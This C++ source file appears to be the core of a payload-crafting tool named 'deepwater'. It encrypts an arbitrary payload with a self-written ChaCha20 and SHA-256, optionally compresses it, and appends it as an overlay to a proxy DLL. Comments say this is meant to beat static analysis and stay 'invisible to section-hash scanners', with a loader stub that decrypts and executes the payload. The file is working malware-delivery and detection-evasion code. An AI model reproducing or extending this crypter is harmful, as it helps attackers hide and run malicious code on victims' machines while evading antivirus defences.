// language: C++, file: src/craft.cpp, target: Windows 11, MSVC (C++17) / Linux
// deepwater core: capsule codec + PE overlay plumbing (Phase 12).
//
// Self-contained ChaCha20 + SHA-256 (no OpenSSL, no Windows CryptoAPI), zlib
// for deflate. The codec is pure C++17 and builds on Linux for unit tests;
// only craft_dll() does filesystem IO.
#include "craft.hpp"

#include <cstdio>
#include <cstring>
#include <fstream>
#include <random>

// zlib is available on both Windows (the deepwater_core build links it) and
// Linux (system libz). The CMakeLists finds it for the core target.
#include <zlib.h>

namespace deepwater {

// ============================================================================
// ChaCha20 — RFC 8439. 256-bit key, 12-byte nonce, 32-bit counter.
// ============================================================================

static inline uint32_t cc_rotl(uint32_t x, int n) {
    return (x << n) | (x >> (32 - n));
}

static void chacha20_block(const uint32_t in[16], uint8_t out[64]) {
    uint32_t x[16];
    std::memcpy(x, in, sizeof(x));
    for (int i = 0; i < 10; ++i) {  // 20 rounds = 10 double-rounds
        // column quarter-rounds
        x[0] += x[4]; x[12] = cc_rotl(x[12] ^ x[0], 16);
        x[8] += x[12]; x[4]  = cc_rotl(x[4]  ^ x[8], 12);
        x[0] += x[4]; x[12] = cc_rotl(x[12] ^ x[0], 8);
        x[8] += x[12]; x[4]  = cc_rotl(x[4]  ^ x[8], 7);
        x[1] += x[5]; x[13] = cc_rotl(x[13] ^ x[1], 16);
        x[9] += x[13]; x[5]  = cc_rotl(x[5]  ^ x[9], 12);
        x[1] += x[5]; x[13] = cc_rotl(x[13] ^ x[1], 8);
        x[9] += x[13]; x[5]  = cc_rotl(x[5]  ^ x[9], 7);
        x[2] += x[6]; x[14] = cc_rotl(x[14] ^ x[2], 16);
        x[10] += x[14]; x[6] = cc_rotl(x[6]  ^ x[10], 12);
        x[2] += x[6]; x[14] = cc_rotl(x[14] ^ x[2], 8);
        x[10] += x[14]; x[6] = cc_rotl(x[6]  ^ x[10], 7);
        x[3] += x[7]; x[15] = cc_rotl(x[15] ^ x[3], 16);
        x[11] += x[15]; x[7] = cc_rotl(x[7]  ^ x[11], 12);
        x[3] += x[7]; x[15] = cc_rotl(x[15] ^ x[3], 8);
        x[11] += x[15]; x[7] = cc_rotl(x[7]  ^ x[11], 7);
        // diagonal quarter-rounds
        x[0] += x[5]; x[15] = cc_rotl(x[15] ^ x[0], 16);
        x[10] += x[15]; x[5] = cc_rotl(x[5]  ^ x[10], 12);
        x[0] += x[5]; x[15] = cc_rotl(x[15] ^ x[0], 8);
        x[10] += x[15]; x[5] = cc_rotl(x[5]  ^ x[10], 7);
        x[1] += x[6]; x[12] = cc_rotl(x[12] ^ x[1], 16);
        x[11] += x[12]; x[6] = cc_rotl(x[6]  ^ x[11], 12);
        x[1] += x[6]; x[12] = cc_rotl(x[12] ^ x[1], 8);
        x[11] += x[12]; x[6] = cc_rotl(x[6]  ^ x[11], 7);
        x[2] += x[7]; x[13] = cc_rotl(x[13] ^ x[2], 16);
        x[8] += x[13]; x[7]  = cc_rotl(x[7]  ^ x[8], 12);
        x[2] += x[7]; x[13] = cc_rotl(x[13] ^ x[2], 8);
        x[8] += x[13]; x[7]  = cc_rotl(x[7]  ^ x[8], 7);
        x[3] += x[4]; x[14] = cc_rotl(x[14] ^ x[3], 16);
        x[9] += x[14]; x[4]  = cc_rotl(x[4]  ^ x[9], 12);
        x[3] += x[4]; x[14] = cc_rotl(x[14] ^ x[3], 8);
        x[9] += x[14]; x[4]  = cc_rotl(x[4]  ^ x[9], 7);
    }
    for (int i = 0; i < 16; ++i) x[i] += in[i];
    for (int i = 0; i < 16; ++i) {
        out[i * 4 + 0] = (uint8_t)(x[i]);
        out[i * 4 + 1] = (uint8_t)(x[i] >> 8);
        out[i * 4 + 2] = (uint8_t)(x[i] >> 16);
        out[i * 4 + 3] = (uint8_t)(x[i] >> 24);
    }
}

void chacha20_init(ChaCha20Ctx& ctx, const uint8_t key[32], const uint8_t nonce[12]) {
    static const uint32_t SIGMA[4] = {0x61707865u, 0x3320646eu, 0x79622d32u, 0x6b206574u};
    ctx.state[0]  = SIGMA[0];
    ctx.state[1]  = SIGMA[1];
    ctx.state[2]  = SIGMA[2];
    ctx.state[3]  = SIGMA[3];
    for (int i = 0; i < 8; ++i)
        ctx.state[4 + i] = (uint32_t)key[i * 4]
                         | ((uint32_t)key[i * 4 + 1] << 8)
                         | ((uint32_t)key[i * 4 + 2] << 16)
                         | ((uint32_t)key[i * 4 + 3] << 24);
    ctx.state[12] = 0;            // counter starts at 0
    for (int i = 0; i < 3; ++i)
        ctx.state[13 + i] = (uint32_t)nonce[i * 4]
                          | ((uint32_t)nonce[i * 4 + 1] << 8)
                          | ((uint32_t)nonce[i * 4 + 2] << 16)
                          | ((uint32_t)nonce[i * 4 + 3] << 24);
}

void chacha20_xor(ChaCha20Ctx& ctx, uint8_t* out, const uint8_t* in, size_t len) {
    uint8_t block[64];
    size_t off = 0;
    while (off < len) {
        chacha20_block(ctx.state, block);
        // increment the 32-bit counter (block 0 is counter 0; we increment
        // after generating so the first block uses counter 0)
        ctx.state[12] += 1;
        size_t n = len - off < 64 ? len - off : 64;
        for (size_t i = 0; i < n; ++i) out[off + i] = in[off + i] ^ block[i];
        off += n;
    }
}

void chacha20_xor(const uint8_t key[32], const uint8_t nonce[12],
                  uint8_t* data, size_t len) {
    ChaCha20Ctx ctx;
    chacha20_init(ctx, key, nonce);
    chacha20_xor(ctx, data, data, len);  // in-place
}

// ============================================================================
// SHA-256 — FIPS 180-4.
// ============================================================================

static const uint32_t SHA256_K[64] = {
    0x428a2f98u,0x71374491u,0xb5c0fbcfu,0xe9b5dba5u,0x3956c25bu,0x59f111f1u,
    0x923f82a4u,0xab1c5ed5u,0xd807aa98u,0x12835b01u,0x243185beu,0x550c7dc3u,
    0x72be5d74u,0x80deb1feu,0x9bdc06a7u,0xc19bf174u,0xe49b69c1u,0xefbe4786u,
    0x0fc19dc6u,0x240ca1ccu,0x2de92c6fu,0x4a7484aau,0x5cb0a9dcu,0x76f988dau,
    0x983e5152u,0xa831c66du,0xb00327c8u,0xbf597fc7u,0xc6e00bf3u,0xd5a79147u,
    0x06ca6351u,0x14292967u,0x27b70a85u,0x2e1b2138u,0x4d2c6dfcu,0x53380d13u,
    0x650a7354u,0x766a0abbu,0x81c2c92eu,0x92722c85u,0xa2bfe8a1u,0xa81a664bu,
    0xc24b8b70u,0xc76c51a3u,0xd192e819u,0xd6990624u,0xf40e3585u,0x106aa070u,
    0x19a4c116u,0x1e376c08u,0x2748774cu,0x34b0bcb5u,0x391c0cb3u,0x4ed8aa4au,
    0x5b9cca4fu,0x682e6ff3u,0x748f82eeu,0x78a5636fu,0x84c87814u,0x8cc70208u,
    0x90befffau,0xa4506cebu,0xbef9a3f7u,0xc67178f2u
};

static inline uint32_t sha_rotr(uint32_t x, int n) {
    return (x >> n) | (x << (32 - n));
}

void sha256_init(Sha256Ctx& s) {
    s.h[0]=0x6a09e667u; s.h[1]=0xbb67ae85u; s.h[2]=0x3c6ef372u; s.h[3]=0xa54ff53au;
    s.h[4]=0x510e527fu; s.h[5]=0x9b05688cu; s.h[6]=0x1f83d9abu; s.h[7]=0x5be0cd19u;
    s.total_len = 0;
    s.buf_len = 0;
}

static void sha256_compress(Sha256Ctx& s, const uint8_t block[64]) {
    uint32_t w[64];
    for (int i = 0; i < 16; ++i)
        w[i] = ((uint32_t)block[i*4] << 24) | ((uint32_t)block[i*4+1] << 16)
             | ((uint32_t)block[i*4+2] << 8) | (uint32_t)block[i*4+3];
    for (int i = 16; i < 64; ++i) {
        // sigma0/sigma1 with inline ROTR (ROTR(x,n) = (x>>n)|(x<<(32-n)))
        uint32_t a0 = w[i-15], a1 = w[i-2];
        uint32_t s0 = ((a0>>7)|(a0<<25)) ^ ((a0>>18)|(a0<<14)) ^ (a0>>3);
        uint32_t s1 = ((a1>>17)|(a1<<15)) ^ ((a1>>19)|(a1<<13)) ^ (a1>>10);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
    }
    uint32_t a=s.h[0], b=s.h[1], c=s.h[2], d=s.h[3];
    uint32_t e=s.h[4], f=s.h[5], g=s.h[6], h=s.h[7];
    for (int i = 0; i < 64; ++i) {
        // Sigma1, ch, Sigma0, maj with inline ROTR
        uint32_t S1 = ((e>>6)|(e<<26)) ^ ((e>>11)|(e<<21)) ^ ((e>>25)|(e<<7));
        uint32_t ch = (e & f) ^ ((~e) & g);
        uint32_t t1 = h + S1 + ch + SHA256_K[i] + w[i];
        uint32_t S0 = ((a>>2)|(a<<30)) ^ ((a>>13)|(a<<19)) ^ ((a>>22)|(a<<10));
        uint32_t mj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t t2 = S0 + mj;
        h=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    s.h[0]+=a; s.h[1]+=b; s.h[2]+=c; s.h[3]+=d;
    s.h[4]+=e; s.h[5]+=f; s.h[6]+=g; s.h[7]+=h;
}

void sha256_update(Sha256Ctx& s, const uint8_t* data, size_t len) {
    s.total_len += len;
    while (len > 0) {
        size_t take = 64 - s.buf_len;
        if (take > len) take = len;
        std::memcpy(s.buf + s.buf_len, data, take);
        s.buf_len += take;
        data += take;
        len -= take;
        if (s.buf_len == 64) {
            sha256_compress(s, s.buf);
            s.buf_len = 0;
        }
    }
}

void sha256_final(Sha256Ctx& s, uint8_t out[32]) {
    // append 0x80
    s.buf[s.buf_len++] = 0x80;
    if (s.buf_len > 56) {
        while (s.buf_len < 64) s.buf[s.buf_len++] = 0;
        sha256_compress(s, s.buf);
        s.buf_len = 0;
    }
    while (s.buf_len < 56) s.buf[s.buf_len++] = 0;
    uint64_t bitlen = s.total_len * 8;
    // SHA-256 length is big-endian: MSB at buf[56], LSB at buf[63].
    for (int i = 0; i < 8; ++i) s.buf[56 + i] = (uint8_t)(bitlen >> (56 - i * 8));
    sha256_compress(s, s.buf);
    for (int i = 0; i < 8; ++i) {
        out[i*4+0] = (uint8_t)(s.h[i] >> 24);
        out[i*4+1] = (uint8_t)(s.h[i] >> 16);
        out[i*4+2] = (uint8_t)(s.h[i] >> 8);
        out[i*4+3] = (uint8_t)(s.h[i]);
    }
}

void sha256(const uint8_t* data, size_t len, uint8_t out[32]) {
    Sha256Ctx s;
    sha256_init(s);
    sha256_update(s, data, len);
    sha256_final(s, out);
}

// ============================================================================
// zlib deflate / inflate wrappers.
// ============================================================================

std::vector<uint8_t> zlib_deflate(const uint8_t* data, size_t len) {
    uLong bound = compressBound((uLong)len);
    std::vector<uint8_t> out(bound);
    uLongf out_len = bound;
    // zlib-format (windowBits 15) stream with default compression.
    if (compress2(out.data(), &out_len, data, (uLong)len, Z_DEFAULT_COMPRESSION) != Z_OK)
        return {};
    out.resize(out_len);
    return out;
}

std::vector<uint8_t> zlib_inflate(const uint8_t* data, size_t len, size_t max_out) {
    std::vector<uint8_t> out;
    size_t cap = len * 4 + 4096;
    if (cap > max_out) cap = max_out;
    out.resize(cap);
    uLongf out_len = (uLongf)cap;
    int rc = uncompress(out.data(), &out_len, data, (uLong)len);
    if (rc == Z_OK) {
        out.resize(out_len);
        return out;
    }
    // uncompress needs the exact size; fall back to streaming inflate so we
    // can grow. This is the path the loader stub would take if it used zlib.
    z_stream zs;
    std::memset(&zs, 0, sizeof(zs));
    if (inflateInit(&zs) != Z_OK) return {};
    zs.next_in = (Bytef*)data;
    zs.avail_in = (uInt)len;
    out.clear();
    uint8_t tmp[16384];
    int r;
    do {
        zs.next_out = tmp;
        zs.avail_out = sizeof(tmp);
        r = inflate(&zs, Z_NO_FLUSH);
        if (r != Z_OK && r != Z_STREAM_END) { inflateEnd(&zs); return {}; }
        size_t have = sizeof(tmp) - zs.avail_out;
        if (out.size() + have > max_out) { inflateEnd(&zs); return {}; }
        out.insert(out.end(), tmp, tmp + have);
    } while (r != Z_STREAM_END);
    inflateEnd(&zs);
    return out;
}

// ============================================================================
// capsule pack / unpack / decrypt.
// ============================================================================

static void put_u32_le(std::vector<uint8_t>& v, uint32_t x) {
    v.push_back((uint8_t)x);
    v.push_back((uint8_t)(x >> 8));
    v.push_back((uint8_t)(x >> 16));
    v.push_back((uint8_t)(x >> 24));
}
static uint32_t get_u32_le(const uint8_t* p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8)
         | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static void put_u64_le(std::vector<uint8_t>& v, uint64_t x) {
    for (int i = 0; i < 8; ++i) v.push_back((uint8_t)(x >> (i * 8)));
}
static uint64_t get_u64_le(const uint8_t* p) {
    uint64_t x = 0;
    for (int i = 0; i < 8; ++i) x |= (uint64_t)p[i] << (i * 8);
    return x;
}

static void fill_random(uint8_t* buf, size_t n) {
    // std::random_device is the portable CSPRNG-ish source; on Windows MSVC
    // it backs onto BCryptGenRandom, on Linux /dev/urandom. Good enough for
    // per-craft keying — the threat model is static analysis, not key reuse.
    std::random_device rd;
    for (size_t i = 0; i < n; ++i) buf[i] = (uint8_t)rd();
}

PackResult pack_capsule(const std::vector<uint8_t>& plaintext,
                        const CraftOptions& opts) {
    PackResult r;
    // 1. optionally deflate
    std::vector<uint8_t> body;
    if (opts.deflate && plaintext.size() > 0) {
        body = zlib_deflate(plaintext.data(), plaintext.size());
        if (body.empty()) {
            r.error = "deflate failed";
            return r;
        }
        r.capsule.flags = kCapsuleFlagDeflated;
    } else {
        body = plaintext;
        r.capsule.flags = 0;
    }
    // 2. key + nonce
    if (opts.deterministic_key) {
        std::memset(r.capsule.key, 0, 32);
        std::memset(r.capsule.nonce, 0, 12);
    } else {
        fill_random(r.capsule.key, 32);
        fill_random(r.capsule.nonce, 12);
    }
    // 3. SHA-256 of the *plaintext* (verified after decrypt+inflate)
    sha256(plaintext.data(), plaintext.size(), r.capsule.sha);
    // 4. encrypt the (possibly compressed) body in place
    r.capsule.ciphertext = body;
    chacha20_xor(r.capsule.key, r.capsule.nonce,
                 r.capsule.ciphertext.data(), r.capsule.ciphertext.size());
    // 5. metadata
    r.capsule.version = kCapsuleVersion;
    r.capsule.orig_len = (uint32_t)plaintext.size();
    r.capsule.enc_len = (uint32_t)r.capsule.ciphertext.size();
    // 6. serialize
    std::vector<uint8_t>& out = r.bytes;
    out.reserve(kCapsuleHeaderLen + r.capsule.ciphertext.size());
    put_u32_le(out, kCapsuleMagic);
    put_u32_le(out, r.capsule.version);
    put_u32_le(out, r.capsule.flags);
    put_u32_le(out, r.capsule.orig_len);
    put_u32_le(out, r.capsule.enc_len);
    out.insert(out.end(), r.capsule.key, r.capsule.key + 32);
    out.insert(out.end(), r.capsule.nonce, r.capsule.nonce + 12);
    out.insert(out.end(), r.capsule.sha, r.capsule.sha + 32);
    out.insert(out.end(), r.capsule.ciphertext.begin(), r.capsule.ciphertext.end());
    r.ok = true;
    return r;
}

UnpackResult unpack_capsule(const uint8_t* data, size_t len) {
    UnpackResult r;
    if (len < kCapsuleHeaderLen) { r.error = "truncated capsule header"; return r; }
    if (get_u32_le(data) != kCapsuleMagic) { r.error = "bad capsule magic"; return r; }
    r.capsule.version  = get_u32_le(data + 4);
    r.capsule.flags    = get_u32_le(data + 8);
    r.capsule.orig_len = get_u32_le(data + 12);
    r.capsule.enc_len  = get_u32_le(data + 16);
    if (r.capsule.version != kCapsuleVersion) { r.error = "unsupported capsule version"; return r; }
    if (r.capsule.enc_len > 64u * 1024 * 1024) { r.error = "capsule too large"; return r; }
    if (len < kCapsuleHeaderLen + (size_t)r.capsule.enc_len) { r.error = "truncated ciphertext"; return r; }
    std::memcpy(r.capsule.key,   data + 20, 32);
    std::memcpy(r.capsule.nonce, data + 52, 12);
    std::memcpy(r.capsule.sha,   data + 64, 32);
    r.capsule.ciphertext.assign(data + kCapsuleHeaderLen,
                                data + kCapsuleHeaderLen + r.capsule.enc_len);
    r.ok = true;
    return r;
}

DecryptResult decrypt_capsule(const Capsule& c) {
    DecryptResult r;
    if (c.enc_len != c.ciphertext.size()) {
        r.error = "enc_len / ciphertext size mismatch";
        return r;
    }
    std::vector<uint8_t> body = c.ciphertext;
    chacha20_xor(c.key, c.nonce, body.data(), body.size());
    if (c.flags & kCapsuleFlagDeflated) {
        r.plaintext = zlib_inflate(body.data(), body.size(), 64ull * 1024 * 1024);
        if (r.plaintext.empty() && c.orig_len > 0) {
            r.error = "inflate failed";
            return r;
        }
    } else {
        r.plaintext = body;
    }
    if (r.plaintext.size() != c.orig_len) {
        r.error = "plaintext length mismatch";
        return r;
    }
    uint8_t digest[32];
    sha256(r.plaintext.data(), r.plaintext.size(), digest);
    if (std::memcmp(digest, c.sha, 32) != 0) {
        r.error = "SHA-256 mismatch — tamper or corruption";
        return r;
    }
    r.ok = true;
    return r;
}

// ============================================================================
// PE overlay append / extract.
// ============================================================================

OverlayAppendResult append_overlay(const std::vector<uint8_t>& pe_bytes,
                                   const std::vector<uint8_t>& capsule_bytes) {
    OverlayAppendResult r;
    if (pe_bytes.size() < 64) { r.error = "input too small to be a PE"; return r; }
    if (has_overlay(pe_bytes)) { r.error = "input already carries an overlay"; return r; }
    if (capsule_bytes.size() < kCapsuleHeaderLen) { r.error = "capsule too small"; return r; }
    r.overlay_offset = pe_bytes.size();
    r.bytes = pe_bytes;
    r.bytes.insert(r.bytes.end(), capsule_bytes.begin(), capsule_bytes.end());
    put_u64_le(r.bytes, r.overlay_offset);
    put_u64_le(r.bytes, kOverlayMagic);
    r.ok = true;
    return r;
}

bool has_overlay(const std::vector<uint8_t>& pe_bytes) {
    if (pe_bytes.size() < kOverlayTrailerLen) return false;
    const uint8_t* p = pe_bytes.data() + pe_bytes.size() - 8;
    return get_u64_le(p) == kOverlayMagic;
}

OverlayExtractResult extract_overlay(const std::vector<uint8_t>& pe_bytes) {
    OverlayExtractResult r;
    if (!has_overlay(pe_bytes)) { r.error = "no overlay trailer"; return r; }
    const uint8_t* tail = pe_bytes.data() + pe_bytes.size() - kOverlayTrailerLen;
    uint64_t off = get_u64_le(tail);
    uint64_t cap_end = pe_bytes.size() - kOverlayTrailerLen;
    if (off > cap_end || off + kCapsuleHeaderLen > cap_end) {
        r.error = "overlay offset out of range";
        return r;
    }
    size_t cap_len = (size_t)(cap_end - off);
    r.capsule_bytes.assign(pe_bytes.data() + off, pe_bytes.data() + off + cap_len);
    r.overlay_offset = off;
    r.ok = true;
    return r;
}

// ============================================================================
// craft_dll — IO entry point.
// ============================================================================

static bool read_file(const std::string& path, std::vector<uint8_t>& out) {
    std::ifstream f(path, std::ios::binary);
    if (!f) return false;
    f.seekg(0, std::ios::end);
    std::streamoff sz = f.tellg();
    if (sz < 0) return false;
    f.seekg(0, std::ios::beg);
    out.resize((size_t)sz);
    if (sz > 0) f.read((char*)out.data(), sz);
    return (bool)f || f.eof();
}

static bool write_file(const std::string& path, const std::vector<uint8_t>& bytes) {
    std::ofstream f(path, std::ios::binary | std::ios::trunc);
    if (!f) return false;
    if (!bytes.empty()) f.write((const char*)bytes.data(), (std::streamsize)bytes.size());
    return (bool)f;
}

CraftResult craft_dll(const CraftCmdOptions& opts) {
    CraftResult r;
    std::vector<uint8_t> pe, payload;
    if (!read_file(opts.proxy_dll, pe)) {
        r.error = "cannot read proxy DLL: " + opts.proxy_dll;
        return r;
    }
    if (!read_file(opts.payload, payload)) {
        r.error = "cannot read payload: " + opts.payload;
        return r;
    }
    if (payload.empty()) {
        r.error = "payload is empty";
        return r;
    }
    CraftOptions co;
    co.deflate = opts.deflate;
    PackResult pr = pack_capsule(payload, co);
    if (!pr.ok) { r.error = pr.error; return r; }
    OverlayAppendResult ar = append_overlay(pe, pr.bytes);
    if (!ar.ok) { r.error = ar.error; return r; }
    if (!write_file(opts.out_path, ar.bytes)) {
        r.error = "cannot write output: " + opts.out_path;
        return r;
    }
    r.ok = true;
    r.orig_len = pr.capsule.orig_len;
    r.enc_len = pr.capsule.enc_len;
    r.overlay_offset = ar.overlay_offset;
    r.out_size = ar.bytes.size();
    char buf[256];
    std::snprintf(buf, sizeof(buf), "payload %u bytes -> capsule %u bytes (deflate=%s)",
                  r.orig_len, r.enc_len, opts.deflate ? "on" : "off");
    r.notes.push_back(buf);
    std::snprintf(buf, sizeof(buf), "overlay appended at offset 0x%llx, total size %llu bytes",
                  (unsigned long long)r.overlay_offset, (unsigned long long)r.out_size);
    r.notes.push_back(buf);
    r.notes.push_back("overlay is post-section: invisible to section-hash scanners");
    r.notes.push_back("loader stub (runtime/dw_loader.c) reads itself, seeks EOF-16, decrypts, verifies, executes");
    return r;
}

} // namespace deepwater
